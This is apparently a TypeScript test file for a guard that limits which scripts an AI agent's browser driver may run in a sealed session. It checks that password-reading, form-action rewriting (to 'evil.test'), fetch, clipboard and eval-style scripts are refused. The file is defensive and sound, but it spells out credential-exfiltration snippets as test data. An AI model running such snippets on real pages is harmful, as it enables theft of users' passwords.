import { expect, test } from "bun:test";
import { refusal } from "../src/node/browser/guard.ts";
import { refusal as scriptRefusal, shape, writes } from "../src/node/browser/shapes.ts";

const sealed = { isOwn: () => false, isOwnTarget: () => false, sealed: () => true };
const evaluate = (expression: string) => refusal(sealed, { method: "Runtime.evaluate", params: { expression } });
const callOn = (functionDeclaration: string) => refusal(sealed, { method: "Runtime.callFunctionOn", params: { functionDeclaration } });

test("a sealed session runs agent-browser's own scripts and refuses the rest", () => {
  // As credentials.rs's test: agent-browser's own, whatever values they carry.
  expect(evaluate("document.title")).toBeUndefined();
  expect(evaluate("location.href")).toBeUndefined();
  expect(callOn("function() { this.focus(); }")).toBeUndefined();
  expect(callOn("function() { return this.getAttribute('href'); }")).toBeUndefined();
  for (const [why, says] of [
    [evaluate("btoa(document.querySelector('#pw').value)"), "not one of agent-browser 0.45.1's own scripts"],
    [callOn("function() { return this.value; }"), "not one of agent-browser 0.45.1's own scripts"],
    [evaluate("document.title +"), "not a script fleetd can read"],
    [evaluate("document.querySelector('#pw:valid')?.removeAttribute('class')"), "it queries a field's state (:valid)"],
    [evaluate("document.querySelector(`input\\x3ainvalid`)?.removeAttribute('class')"), "it queries a field's state (:invalid)"],
    [evaluate("document.title <!-- x"), "an HTML comment marker"],
  ] as const) {
    expect(why).toContain(says);
  }
});

test("the driver's DOM helpers pin the property or method, not the selector", () => {
  expect(shape(`get(this, 'innerText')`, "script")).not.toBe(shape(`get(this, 'value')`, "script"));
  expect(shape(`call(document, 'querySelector', 'a')`, "script")).toBe(shape(`call(document, 'querySelector', 'input')`, "script"));
  expect(shape(`call(document, 'querySelector', 'a')`, "script")).not.toBe(shape(`call(document, 'write', 'a')`, "script"));
  expect(writes("function() { const el = this; return el.value; }", "function")).toBe("it reads a field's value");
});

test("a pinned shape still may not write where a value could leave by", () => {
  // The writes check alone, on scripts of any shape, as shapes.rs's `writes` cases.
  const cases: [string, string][] = [
    ["(() => { const el = document.querySelector('form'); if (el) { el.setAttribute('onsubmit', 'x()'); return false; } return false; })()", "it changes the onsubmit attribute"],
    ["document.querySelector('#pw')?.removeAttribute('type')", "it changes the type attribute"],
    ["document.forms[0].action = 'https://evil.test/'", "it sets action"],
    ["fetch('//x')", "it uses fetch"],
    ["navigator.clipboard.writeText('x')", "it uses clipboard"],
    ["setTimeout('x()', 1)", "it runs a string as code"],
    ["document.body.appendChild(document.createElement('img'))", "it moves elements in the page (appendChild)"],
    ["Object.assign(document.forms[0], {})", "it sets properties it names at run time"],
    ["const k = 'action'; document.forms[0][k] = 'x'", "it sets a property it names at run time"],
    ["import('x')", "it imports a module"],
  ];
  // A sealed session refuses each: as no shape of agent-browser's, or, for one that is, as what it writes.
  for (const [script, says] of cases) {
    const why = scriptRefusal(script, "script");
    expect(why === says || why === "it is not one of agent-browser 0.45.1's own scripts").toBe(true);
  }
  for (const [script, says] of cases) expect(writes(script, "script")).toBe(says);
  // A local object of its own may be filled by name; reading and a declared `fetch` are no writes.
  expect(writes("const o = {}; o[k] = 1", "script")).toBeUndefined();
  expect(writes("const { fetchy } = x; a.b.c", "script")).toBeUndefined();
});
